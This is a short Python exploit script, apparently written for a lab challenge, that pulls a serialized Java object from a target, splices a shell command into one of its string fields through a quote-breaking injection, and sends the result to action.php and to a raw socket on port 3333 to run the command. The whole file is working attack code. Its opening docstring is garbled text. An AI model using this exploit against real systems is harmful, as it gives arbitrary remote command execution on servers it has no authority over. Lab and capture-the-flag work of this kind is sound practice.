"""Interact with the authorized You're in a cave lab's Java Action service."""

import base64
import socket
import sys
import urllib.parse
import urllib.request


host = sys.argv[1]
command = sys.argv[2]

template = base64.b64decode(urllib.request.urlopen(f"http://{host}/matches", timeout=10).read())
marker = template.index(b"\x78\x70\x74") + 2
old_length = int.from_bytes(template[marker + 1 : marker + 3], "big")
payload = f'";{command};echo "'.encode()
serialised = (
    template[: marker + 1]
    + len(payload).to_bytes(2, "big")
    + payload
    + template[marker + 3 + old_length :]
)
query = urllib.parse.quote(f"<x>{base64.b64encode(serialised).decode()}</x>", safe="")
path = f"action.php?{query}"
print("HTTP reflection:", urllib.request.urlopen(f"http://{host}/{path}", timeout=10).read()[:80])
with socket.create_connection((host, 3333), timeout=10) as connection:
    print(connection.recv(2048).decode(errors="replace"), end="")
    connection.sendall((path + "\n").encode())
    print(connection.recv(65535).decode(errors="replace"), end="")
